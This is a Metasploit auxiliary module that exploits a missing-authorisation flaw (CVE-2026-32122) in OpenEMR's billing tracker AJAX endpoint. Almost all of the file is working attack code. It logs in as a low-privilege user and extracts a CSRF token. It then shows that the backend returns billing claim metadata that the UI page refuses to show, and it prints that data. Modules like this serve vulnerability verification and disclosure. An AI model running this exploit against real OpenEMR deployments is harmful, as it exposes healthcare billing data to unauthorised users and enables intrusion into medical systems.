class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Claim File Tracker AJAX Missing Authorization',
        'Description' => %q{
          Missing function-level authorization (CWE-862) in OpenEMR prior to 8.0.0.1.
          The Claim File Tracker UI (interface/billing/billing_tracker.php) enforces the
          acct/eob|bill ACL, but its data backend library/ajax/billing_tracker_ajax.php
          enforces only a CSRF token with no ACL. Any authenticated user can read billing
          claim-file metadata (x12 partners, filenames, claim IDs, transmission status).

          This module performs a differential check: it verifies that the UI page denies
          access to the low-privilege user while the AJAX endpoint returns valid JSON data,
          proving the missing function-level access control.
        },
        'Author' => [
          'AMENDER / Rezwanul Haque',
          'AMENDER'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-32122']
        ],
        'DisclosureDate' => 'Mar 11, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication (low-privilege user)', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  def target_uri
    @target_uri ||= URI.parse(datastore['TARGETURI'])
  end

  def run
    cookies = do_login
    return if cookies.nil?

    csrf_token = get_csrf_token(cookies)
    return if csrf_token.nil?

    check_vulnerability(cookies, csrf_token)
  end

  def do_login
    print_status('Initiating two-phase login sequence...')

    login_screen_uri = normalize_uri(target_uri.path, 'interface', 'login', 'login.php')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => login_screen_uri,
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('No response from login screen - connection failed')
      return nil
    end

    cookies = res.get_cookies
    print_status("Session seeded, cookies obtained")

    login_uri = normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php')
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => login_uri,
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from login POST - connection failed')
      return nil
    end

    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    location = res.headers['Location'].to_s

    if location.include?('login_screen.php') || location.include?('error=1')
      print_error('Login failed - check credentials')
      return nil
    end

    unless location.include?('token_main')
      print_error('Login failed - no token_main in redirect (unexpected response)')
      return nil
    end

    print_status('Two-phase login: following token_main redirect to finalize session...')

    if location.start_with?('/')
      finalize_uri = location
    else
      finalize_uri = normalize_uri(target_uri.path, location)
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => finalize_uri,
      'cookie' => cookies
    )

    unless res
      print_error('Failed to finalize two-phase login')
      return nil
    end

    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    print_good("Authenticated as '#{datastore['USERNAME']}'")
    cookies
  end

  def get_csrf_token(cookies)
    print_status('Obtaining CSRF token from dynamic_finder.php...')

    csrf_uri = normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => csrf_uri,
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res && res.body
      print_error('Failed to fetch CSRF token source')
      return nil
    end

    body = res.body.to_s

    if body.include?('Site ID is missing') || body.include?('login_screen.php')
      print_error('Session invalid - Site ID missing or session timeout')
      return nil
    end

    csrf_token = nil
    if body =~ /name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/i
      csrf_token = ::Regexp.last_match(1)
    elsif body =~ /value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/i
      csrf_token = ::Regexp.last_match(1)
    end

    unless csrf_token
      print_error('Could not extract CSRF token from response')
      return nil
    end

    print_status("CSRF token obtained: #{csrf_token[0..20]}...")
    csrf_token
  end

  def check_vulnerability(cookies, csrf_token)
    print_status('Performing differential authorization check...')

    ui_uri = normalize_uri(target_uri.path, 'interface', 'billing', 'billing_tracker.php')
    ui_res = send_request_cgi(
      'method' => 'GET',
      'uri' => ui_uri,
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless ui_res
      print_error('No response from UI endpoint')
      return
    end

    ui_body = ui_res.body.to_s.downcase
    ui_denied = ui_body.include?('not authori') || ui_body.include?('access denied') || ui_body.include?('acl')

    ajax_uri = normalize_uri(target_uri.path, 'library', 'ajax', 'billing_tracker_ajax.php')
    ajax_res = send_request_cgi(
      'method' => 'GET',
      'uri' => ajax_uri,
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'csrf_token_form' => csrf_token
      }
    )

    unless ajax_res
      print_error('No response from AJAX endpoint')
      return
    end

    ajax_body = ajax_res.body.to_s

    fail_markers = ['login_screen.php', 'csrfNotVerified', 'not authorized', 'access denied', 'Site ID is missing', 'session timeout']
    fail_markers.each do |marker|
      if ajax_body.downcase.include?(marker.downcase)
        print_error("AJAX request failed - response contains: #{marker}")
        return
      end
    end

    ajax_served = ajax_body.strip.start_with?('{"data"')

    unless ajax_served
      print_error("AJAX endpoint did not return expected JSON data: #{ajax_body[0..120]}")
      return
    end

    if ui_denied && ajax_served
      print_good('CVE-2026-32122 CONFIRMED - billing_tracker_ajax.php serves claim data with no ACL')
      print_good("Low-priv '#{datastore['USERNAME']}': UI page ACL-denied, but AJAX backend returned valid data")
      print_good("AJAX response: #{ajax_body[0..200]}")

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: "Billing tracker AJAX endpoint accessible without acct/eob|bill ACL - User: #{datastore['USERNAME']} - Response: #{ajax_body[0..500]}"
      )
    elsif ajax_served
      print_good('CVE-2026-32122 CONFIRMED - billing_tracker_ajax.php serves claim data with no ACL check')
      print_good("AJAX endpoint returned valid JSON to '#{datastore['USERNAME']}': #{ajax_body[0..200]}")
      print_status('Note: UI page did not explicitly deny access (may have different ACL config)')

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: "Billing tracker AJAX endpoint accessible - CSRF-only protection, no ACL - User: #{datastore['USERNAME']} - Response: #{ajax_body[0..500]}"
      )
    else
      print_error("Vulnerability not confirmed - ui_denied=#{ui_denied}, ajax_served=#{ajax_served}")
      print_error("AJAX response: #{ajax_body[0..120]}")
    end
  end
end
